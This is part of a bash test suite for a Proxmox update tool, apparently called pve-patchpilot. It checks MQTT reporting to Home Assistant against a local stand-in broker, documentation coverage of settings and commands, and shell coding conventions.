eq "mqtt: no excluded guest, no host or run that never was" "0|0" "$(mqs | grep -c guest_103)|$(mqs | grep -cE 'last_host_run|last_guest_run|/host/')"
echo '{"finished": "2026-12-27T05:29:41+0100", "results": [{"host": "pve", "status": "ok"}]}' >"$MQ/last-run-host.json"
eq "mqtt: the host" "ok 2026-12-27T05:29:41+01:00" "$(mqv state 'd["host"], d["host_run"]')"
echo "problems after the reboot: no NAS" >"$MQ/host-problem"; eq "mqtt: ...with problems after its reboot" "problem host: problems after the reboot: no NAS" "$(mqv state 'd["host"], d["problems"][0]')"
echo "2026-12-27 rolled back" >"$MQ/host-hold"; eq "mqtt: ...rolled back, on hold" "on hold host: updates on hold: 2026-12-27 rolled back" "$(mqv state 'd["host"], d["problems"][0]')"
eq "mqtt: a node name with a dot is no topic of its own" "homeassistant/binary_sensor/pve_patchpilot_pve_a/problem/config" "$(mqs x pve.a | head -n 1)"
eq "mqtt: the protocol: lengths, login, QoS 1 and retained" "00 7f 8001 ffff03|101600044d51545404c2003c00026964000175000370c3bc|3308000161000762 7b7d" \
   "$(python3 -I -c 'import sys; sys.path.insert(0, sys.argv[1]); import mqtt
print(*(mqtt._len(n).hex() for n in (0, 127, 128, 65535)), end="|"); print(mqtt.connect_packet("id", "u", "pü").hex(), end="|"); p = mqtt.publish_packet("a", "b{}", 7).hex(); print(p[:16], p[16:])' "$LIB" 2>&1)"
# a stand-in broker: takes the login "u", answers each message, writes the topics to $MQ/got; "e" = an emptied one
cat >"$MQ/broker.py" <<'PY'
import socket, sys
s = socket.create_server(("127.0.0.1", 0)); print(s.getsockname()[1], flush=True)
while True:
    c, _ = s.accept(); f = c.makefile("rb")
    try:
        while (h := f.read(1)):
            n = k = 0
            while True:
                d = f.read(1)[0]; n |= (d & 127) << k; k += 7
                if d < 128: break
            b = f.read(n)
            if h[0] == 0x10: c.sendall(bytes([0x20, 2, 0, 0 if b.endswith(b"\0\x01u\0\x01p") else 4]))
            elif h[0] == 0x33:
                t = int.from_bytes(b[:2], "big")
                with open(sys.argv[1], "a") as o: o.write(("e " if len(b) == t + 4 else "") + b[2:2 + t].decode() + "\n")
                c.sendall(b"\x40\x02" + b[2 + t:4 + t])
            else: break
    except OSError: pass
    c.close()
PY
python3 -I "$MQ/broker.py" "$MQ/got" >"$MQ/port" & MQP=$!
for _ in $(seq 1 50); do [ -s "$MQ/port" ] && break; sleep 0.1; done
mqx() { PP_MQTT_URL=${MQU:-mqtt://127.0.0.1:$(cat "$MQ/port")} PP_MQTT_USER=u PP_MQTT_PASSWORD=${MQPW:-p} python3 -I "$LIB/mqtt.py" "$@" 2>&1; }
eq "mqtt: sent: all of it" "rc0 same" "$(mqx send "$MQ" pve 14 "101 102 103 104"; echo "rc$? $([ "$(cat "$MQ/got")" = "$(mqs | grep -v '^  ')" ] && echo same)")"
: >"$MQ/got"; mqx send "$MQ" pve 14 "101 104"
eq "mqtt: a guest that is gone is taken out" "e homeassistant/sensor/pve_patchpilot_pve/guest_102/config e pve-patchpilot/pve/guest/102" "$(grep '^e ' "$MQ/got" | paste -sd' ')"
: >"$MQ/got"; mqx remove "$MQ"; eq "mqtt: --remove: everything" "0 yes" "$(grep -vc '^e ' "$MQ/got") $([ "$(wc -l <"$MQ/got")" -ge 9 ] && echo yes)"
eq "mqtt: wrong password" "the broker refused the login: wrong user or password rc1" "$(MQPW=x mqx check) $(MQPW=x mqx check >/dev/null; echo "rc$?")"
kill "$MQP"; wait "$MQP" 2>/dev/null
eq "mqtt: no broker there" "1" "$(mqx check | grep -c '^no connection to 127.0.0.1: ')"
eq "mqtt: an address it can't use" "3" "$(for u in 192.0.2.1:1883 mqtt://u:p@192.0.2.1 http://192.0.2.1; do MQU=$u mqx check; done | grep -c '^MQTT_URL must look like')"
mqw() { ( MQTT_URL=$1; DRY_RUN=$2; log() { echo "$*"; }; mqtt_py() { echo "no route"; return 1; }; all_guest_ids() { :; }; mqtt_send; echo "rc$?" ) | paste -sd'|'; }
eq "mqtt: off, a dry run: nothing; no broker: a line in the log" "rc0;rc0;WARN: MQTT: nothing sent to Home Assistant: no route|rc1" "$(mqw "" 0);$(mqw mqtt://x 1);$(mqw mqtt://x 0)"

echo "== documentation: every setting and command is in it"
if [ -r "$HERE/../docs/how-it-works.md" ] && [ -r "$HERE/../README.md" ]; then
    # DOC is the settings reference only: a mention elsewhere in the file doesn't count
    undocumented() { python3 -I -c 'import re, sys; sys.path.insert(0, sys.argv[1]); import ppconf
doc = open(sys.argv[2]).read().split("## Config reference", 1)[1]
print(" ".join(sorted(k for k in {**ppconf.GLOBAL, **ppconf.GUEST_ONLY} if not re.search(r"\b" + k + r"\b", doc))))' "$LIB" "$1"; }
    eq "docs: every setting is in how-it-works.md's config reference" "" "$(undocumented "$HERE/../docs/how-it-works.md")"
    DT=$(mktemp); sed 's/KERNEL_TRIAL/x/g' "$HERE/../docs/how-it-works.md" >"$DT"
    eq "docs: a missing setting is found" "KERNEL_TRIAL" "$(undocumented "$DT")"; rm -f "$DT"
    # commands: the names bin/pve-patchpilot accepts (init is the old name of discover)
    cmds=$(sed -n '/^case \$cmd in/,/^esac/p' "$HERE/../bin/pve-patchpilot" | grep -oE '^    [a-z|-]+' | tr -d ' ' | tr '|' '\n' | grep -vE '^(-.*|init)$' | sort -u)
    miss() { local c; for c in $cmds; do grep -qE "(pve-patchpilot|\|) $c( |\$)" <<<"$1" || echo "$c"; done | paste -sd' '; }
    eq "docs: the command names were found" "yes" "$([ "$(wc -w <<<"$cmds")" -ge 20 ] && echo yes || echo "only: $cmds")"
    eq "docs: every command is in the README" "" "$(miss "$(sed -n '/^## Commands/,/^## Configure/p' "$HERE/../README.md")")"
    eq "docs: every command is in the built-in help" "" "$(miss "$(sed -n '2,/^[^#]/p' "$HERE/../bin/pve-patchpilot")")"
fi

echo "== how the scripts are written"
eq "no pipe into grep -q on the host: finds (see common.sh)" "" \
   "$(grep -nE '[^|]\| *grep -[a-zA-Z]*q' "$LIB"/*.sh | grep -vE 'docker --version|rc-status|apt-mark hold|\^W: Failed to fetch' | sed 's|.*/||')"
eq "no <FILE 2>/dev/null: a missing file is still reported; 2>/dev/null <FILE" "" "$(grep -nE '<"?\$[^ |]+"? 2>/dev/null' "$LIB"/*.sh | sed 's|.*/||')"
eq "nothing unexpected on stderr" "" "$(grep -v 'Broken pipe' "$TMPDIR/stderr")"   # (GitHub's runner ignores SIGPIPE)

echo; echo "passed=$pass failed=$fail"
[ "$fail" -eq 0 ]
